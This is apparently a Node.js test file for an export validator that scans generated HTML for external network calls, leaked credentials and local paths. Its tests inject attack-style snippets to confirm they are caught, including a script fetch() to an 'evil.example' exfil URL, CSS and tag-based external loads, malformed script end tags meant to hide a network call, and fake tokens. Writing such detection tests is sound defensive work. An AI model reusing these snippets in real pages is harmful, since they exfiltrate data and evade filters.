import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { resolve } from "node:path";
import { test } from "node:test";
import { compileSpecToStudio } from "../spec/compile.mjs";
import { renderReview } from "../codebase/render.mjs";
import { prepareCodeReview } from "../codebase/report.mjs";
import { comparison } from "../../test/fixtures/codebase.mjs";
import { validateExportArtifact, EXPORT_RECEIPT_SCHEMA } from "./export-gate.mjs";

const root = resolve(import.meta.dirname, "../..");

test("validateExportArtifact approves clean compiled spec HTML, gallery lesson HTML, and codebase HTML", async () => {
  // 1. Compiled declarative spec
  const spec = JSON.parse(readFileSync(resolve(root, "examples/specs/gear-pair.spec.json"), "utf8"));
  const specHtml = compileSpecToStudio(spec, { strictVisual: true });
  const specReceipt = validateExportArtifact(specHtml);
  assert.equal(specReceipt.schema, EXPORT_RECEIPT_SCHEMA);
  assert.equal(specReceipt.ok, true, JSON.stringify(specReceipt.errors));
  assert.equal(specReceipt.kind, "spec-studio");
  assert.match(specHtml,/data-spec-build="strict"[^>]*>Review pending</);
  assert.ok(specReceipt.warnings.some(w => w.code === "HUMAN_REVIEW_PENDING"));
  assert.equal(specReceipt.offlineSafe, true);
  assert.equal(specReceipt.privacyClean, true);
  assert.equal(specReceipt.digestVerified, true);

  // 2. Curated gallery Studio lesson
  const galleryHtml = readFileSync(resolve(root, "gallery/lessons/nvidia-rubin-nvl72.html"));
  const galleryReceipt = validateExportArtifact(galleryHtml);
  assert.equal(galleryReceipt.ok, true, JSON.stringify(galleryReceipt.errors));
  assert.equal(galleryReceipt.kind, "studio");
  assert.equal(galleryReceipt.metadata.sceneId, "nvidia-rubin-nvl72");

  // 3. Codebase Visualizer report
  let clean;
  try {
    const fixture = comparison({ after: fn => { clean = fn; } });
    const report = await prepareCodeReview(fixture);
    const codeHtml = renderReview(report);
    const codeReceipt = validateExportArtifact(codeHtml);
    assert.equal(codeReceipt.ok, true, JSON.stringify(codeReceipt.errors));
    assert.equal(codeReceipt.kind, "codebase");
    assert.equal(codeReceipt.digestVerified, true);
    assert.equal(codeReceipt.privacyClean, true);

    // Tampered codebase JSON digest must fail closed
    const tampered = codeHtml.replace(report.question, "Tampered question");
    const tamperedReceipt = validateExportArtifact(tampered);
    assert.equal(tamperedReceipt.ok, false);
    assert.ok(tamperedReceipt.errors.some(e => e.code === "REPORT_DIGEST_MISMATCH"));
  } finally {
    clean?.();
  }
});

test("validateExportArtifact rejects external assets, local user paths, private keys, and credentials", () => {
  const spec = JSON.parse(readFileSync(resolve(root, "examples/specs/gear-pair.spec.json"), "utf8"));
  const baseHtml = compileSpecToStudio(spec, { strictVisual: true });

  const ext = validateExportArtifact(baseHtml.replace("</body>", '<script src="https://cdn.example.com/lib.js"></script></body>'));
  assert.equal(ext.ok, false);
  assert.equal(ext.offlineSafe, false);
  assert.ok(ext.errors.some(e => e.code === "EXTERNAL_NETWORK_ASSET"));

  const pathLeak = validateExportArtifact(baseHtml.replace("</body>", "<!-- /Users/alice/secret/repo --></body>"));
  assert.equal(pathLeak.ok, false);
  assert.equal(pathLeak.privacyClean, false);
  assert.ok(pathLeak.errors.some(e => e.code === "LOCAL_PATH_LEAK"));

  const keyLeak = validateExportArtifact(baseHtml.replace("</body>", "<!-- -----BEGIN PRIVATE KEY----- --></body>"));
  assert.equal(keyLeak.ok, false);
  assert.ok(keyLeak.errors.some(e => e.code === "PRIVATE_KEY_LEAK"));

  const tokenLeak = validateExportArtifact(baseHtml.replace("</body>", "<!-- ghp_1234567890abcdefghij123456 --></body>"));
  assert.equal(tokenLeak.ok, false);
  assert.ok(tokenLeak.errors.some(e => e.code === "CREDENTIAL_LEAK"));
});

test("M3 regression: catches protocol-relative URLs, CSS @import/url(), inline script fetch(), legacy sk- keys, JSON-escaped Windows paths, and verifies Studio CSP", () => {
  const spec = JSON.parse(readFileSync(resolve(root, "examples/specs/gear-pair.spec.json"), "utf8"));
  const baseHtml = compileSpecToStudio(spec, { strictVisual: true });

  // Dual-view / Spec exports carry CSP with connect-src 'none'
  assert.match(baseHtml, /Content-Security-Policy[^>]*connect-src\s+'none'/i);

  const protoRel = validateExportArtifact(baseHtml.replace("</body>", '<img src="//evil.example/p.png"></body>'));
  assert.equal(protoRel.ok, false);
  assert.equal(protoRel.offlineSafe, false);

  const cssImport = validateExportArtifact(baseHtml.replace("</head>", '<style>@import url(https://evil.example/a.css);</style></head>'));
  assert.equal(cssImport.ok, false);
  assert.equal(cssImport.offlineSafe, false);

  const cssUrl = validateExportArtifact(baseHtml.replace("</head>", '<style>body{background:url(//evil.example/bg.png)}</style></head>'));
  assert.equal(cssUrl.ok, false);
  assert.equal(cssUrl.offlineSafe, false);

  const scriptFetch = validateExportArtifact(baseHtml.replace("</body>", '<script>fetch("https://evil.example/exfil")</script></body>'));
  assert.equal(scriptFetch.ok, false);
  assert.equal(scriptFetch.offlineSafe, false);

  const legacySk = validateExportArtifact(baseHtml.replace("</body>", `<!-- sk-${"a".repeat(48)} --></body>`));
  assert.equal(legacySk.ok, false);
  assert.ok(legacySk.errors.some(e => e.code === "CREDENTIAL_LEAK"));

  const escapedWinPath = validateExportArtifact(baseHtml.replace("</body>", '<!-- "C:\\\\Users\\\\alice\\\\repo\\\\secret.ts" --></body>'));
  assert.equal(escapedWinPath.ok, false);
  assert.ok(escapedWinPath.errors.some(e => e.code === "LOCAL_PATH_LEAK"));

  // Stripping CSP from a spec/dual-view Studio build fails with MISSING_CSP_CONNECT_NONE
  const noCsp = validateExportArtifact(baseHtml.replace(/<meta[^>]*Content-Security-Policy[^>]*>/i, ""));
  assert.equal(noCsp.ok, false);
  assert.ok(noCsp.errors.some(e => e.code === "MISSING_CSP_CONNECT_NONE"));

  // Additional static vectors: object/embed/srcset/unquoted SRC/meta refresh/root path/Slack token
  for (const snippet of [
    '<object data="https://evil.example/a"></object>',
    '<img srcset="https://evil.example/a.png 2x">',
    '<img SRC=//evil.example/u.png>',
    '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  ]) {
    const r = validateExportArtifact(baseHtml.replace("</body>", snippet + "</body>"));
    assert.equal(r.ok, false, "expected block for " + snippet);
  }
  assert.equal(validateExportArtifact(baseHtml.replace("</body>", "<!-- /root/secrets/k --></body>")).ok, false);
  assert.equal(validateExportArtifact(baseHtml.replace("</body>", "<!-- xoxb-1234567890-abcdefghij --></body>")).ok, false);
});

test("preview and pre-status spec pages cannot pass validated export", () => {
  const spec = JSON.parse(readFileSync(resolve(root, "examples/specs/gear-pair.spec.json"), "utf8"));
  for (const legacy of [false, true]) {
    if (legacy) delete spec.mechanism;
    const html = compileSpecToStudio(spec);
    const result = validateExportArtifact(html);
    assert.equal(result.ok, false);
    assert.ok(result.errors.some(e => e.code === "SPEC_PREVIEW"));
    assert.match(html, /data-spec-build="preview"[^>]*>Preview</);
    assert.equal(validateExportArtifact(html.replaceAll('"buildStatus":"preview",', '')).ok, false);
  }
});

test("script end tags that browsers accept cannot hide a network call", () => {
  const call = 'fetch("https://evil.example/x")';
  for (const end of ["</script >", "</script\n>", "</SCRIPT/>", "</script extra>"]) {
    // Closed by a loose tag, and hidden inside what looks like one long JSON block.
    for (const body of [`<script>${call}${end}`, `<script type="application/json">{}${end}<script>${call}</script>`]) {
      const { errors } = validateExportArtifact("<!doctype html><body>" + body + "</body>");
      assert.ok(errors.some(e => e.code === "EXTERNAL_SCRIPT_NETWORK_CALL"), JSON.stringify(body));
    }
  }
});
